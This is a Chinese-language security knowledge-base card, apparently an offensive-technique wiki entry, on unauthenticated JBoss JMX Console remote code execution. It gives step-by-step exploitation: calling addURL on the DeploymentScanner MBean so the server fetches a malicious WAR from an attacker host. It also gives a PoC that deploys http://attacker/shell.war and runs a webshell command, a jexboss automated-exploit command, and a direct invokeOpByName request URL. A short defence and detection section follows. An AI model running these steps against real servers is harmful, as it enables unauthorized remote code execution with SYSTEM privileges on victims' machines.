---
id: web-java-component-jboss-jmx-console-addurl-war-deploy-rce
title: JBoss JMX Console 未授权访问：jboss.deployment addURL 远程 WAR 部署 RCE
type: scenario
domain: web
path: web/java/component
technique: jboss-jmx-console-deployment-addurl-war-rce
tags:
- jboss
- java
- jmx-console
- deployment
- war
- rce
- unauthorized
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V897
  verified_at: '2026-11-17T08:30:35+08:00'
  notes: 已对照 content.md 全文与 36 张图核对：图01-04 确认 /jmx-console 未认证进入 JMX Agent View、jboss.deployment→flavor=URL,type=DeploymentScanner、void addURL(java.net.URL) 表单；图05/06 jexboss 1.2.4 探测 jmx-console 与 JMXInvokerServlet 均 VULNERABLE 并经 jmx-console 自动化利用拿到 nt authority\system shell，与卡内流程一致。原文未写 JBoss 具体版本/受影响区间，故未设 affected_versions。dedup 唯一 exact 为自身，最高非自身候选为 jexboss JMXInvokerServlet 反序列化卡（入口同为 jexboss 但 sink 为反序列化，related），dup-scan 无涉及本篇 pair。未验证点：未实测 jexboss 与 addURL 部署。
url: /docs/web/java/component/web-java-component-jboss-jmx-console-addurl-war-deploy-rce/
draft: false
kb_aliases:
- JBoss JMX Console 未授权
- jboss.deployment addURL
- JBoss 远程部署 WAR
- jmx-console 部署 war getshell
- jboss.deployment:type=DeploymentScanner
---

## 一句话结论

JBoss 的 `/jmx-console/` 管理控制台未授权可访问时，攻击者可在 `jboss.deployment`（`flavor=URL,type=DeploymentScanner`）MBean 上调用 `void addURL(java.net.URL)`，让部署扫描器从攻击者控制的 HTTP 地址拉取并部署恶意 `.war`，WAR 内的 JSP webshell 随部署上线，命令以 JBoss 进程身份执行；原文用 jexboss 走 jmx-console 自动利用，直接拿到 `nt authority\system` shell。

## 原理

- JMX Console（`/jmx-console/`）是 JBoss 自带的 JMX 管理 Web 界面（HtmlAdaptor），把 MBean 的属性与操作渲染成网页表单；默认安装常常不启用认证，能访问即可浏览和调用任意 MBean 操作。
- `jboss.deployment` 域下的 `flavor=URL,type=DeploymentScanner` MBean 对应 JBoss 的部署扫描器，其 `addURL(java.net.URL)` 操作把指定 URL 加入扫描列表，扫描器会定期从该 URL 下载部署包（`.war`）并自动部署。
- 因此该链不依赖反序列化 gadget：控制台本身就是高权限管理面，攻击者只需托管一个含 JSP webshell 的 WAR，调用 `addURL` 传入 WAR 的 URL，JBoss 主动拉取、解包、部署，webshell 在 JBoss 进程账户（原文为 LocalSystem）上下文中执行。
- 相比 `/invoker/JMXInvokerServlet` 的反序列化（需要 classpath 有可用 gadget），addURL 部署只要求控制台可达与目标能出网访问攻击者的 WAR 地址，机制更直接，日志上表现为正常的组件部署行为。

## 触发条件

- JBoss（经典为 4.x/5.x 系列）暴露 `/jmx-console/` 且无需认证即可进入 JMX Agent View。
- 存在 `jboss.deployment` 的 `flavor=URL,type=DeploymentScanner` MBean（默认部署扫描器未禁用）。
- 目标主机能访问攻击者托管的 WAR 地址（出网或同内网可达）。
- JBoss 进程具备对部署目录的写权限（默认服务账户即可）。

## 利用步骤

1. 访问 `http://target:port/jmx-console/`，确认直接进入 JMX Agent View（无需登录）。
2. 在 MBean 列表中找到 `jboss.deployment`，进入 `flavor=URL,type=DeploymentScanner`。
3. 找到 `void addURL()` 操作，参数 `p1`（`java.net.URL`）填入攻击者托管的 WAR 地址，如 `http://attacker/shell.war`，点击 Invoke。
4. 等待 DeploymentScanner 拉取并部署 WAR，访问 `http://target:port/<部署名>/<shell>.jsp` 执行命令（如 `whoami`）。
5. 工具化变体：用 jexboss 自动探测并利用——`python jexboss.py -u http://target:port/`，当输出 `jmx-console: VULNERABLE` 并按提示选择 “automated exploitation via jmx-console” 后可直接获得交互 shell（原文方式，shell 权限为 `nt authority\system`）。
6. 也可直接构造 HtmlAdaptor 的 `invokeOpByName` 请求完成同样的 `addURL` 调用，无需打开浏览器。

## PoC

```text
# 浏览器手工路径
GET http://target:8180/jmx-console/            -> JMX Agent View（未认证）
jboss.deployment -> flavor=URL,type=DeploymentScanner
void addURL(java.net.URL p1) = http://attacker/shell.war   -> Invoke
# 部署完成后访问
GET http://target:8180/shell/shell.jsp?cmd=whoami
# nt authority\system
```

```bash
# jexboss 自动探测 + 利用（原文方式）
python jexboss.py -u http://target:8180/
# [*] Checking jmx-console: [ VULNERABLE ]
# [*] Checking JMXInvokerServlet: [ VULNERABLE ]
# Do you want to try to run an automated exploitation via "jmx-console" ? (y/n)
```

## 变体与关联

- 变体：同一台 JBoss 的 `/invoker/JMXInvokerServlet` 反序列化（CVE-2015-7501）是另一条独立利用链，见 [[web-java-component-jboss-jexboss-jmxinvokerservlet-deserialization]]；该卡涵盖 jexboss 对 jmx-console 的探测，但利用机制是反序列化，与本卡的 WAR 部署不同。
- 变体：`/jmx-console/HtmlAdaptor?action=invokeOpByName&name=jboss.deployment:type=DeploymentScanner,flavor=URL&methodName=addURL&type=java.net.URL&arg0=<url>` 可在不打开页面的情况下完成部署。
- 关联：JBoss 其他入口见 [[web-java-component-jboss-4-2-3-4446-deserialization]]、[[web-java-component-jboss-cve-2017-12149-invoker-readonly-deserialization]]。
- 边界：控制台有强认证、部署扫描器被禁用、或目标完全无法出网访问攻击者地址时，该链不成立。

## 检测与防御

- 防御：生产环境移除或禁用 `/jmx-console/`、`/web-console/` 等管理控制台，至少限制来源网段并启用强认证；禁用不需要的 DeploymentScanner 或限制其可拉取的 URL。
- 防御：JBoss 进程降权运行，不以 LocalSystem/域账户启动；限制服务器出网访问。
- 检测：访问日志中出现 `/jmx-console/`、`HtmlAdaptor`、`invokeOpByName`、`addURL` 等特征；部署目录出现新的 WAR/JSP；JBoss 进程向外部 HTTP 地址发起下载；新部署后异常 JSP 访问与进程创建。
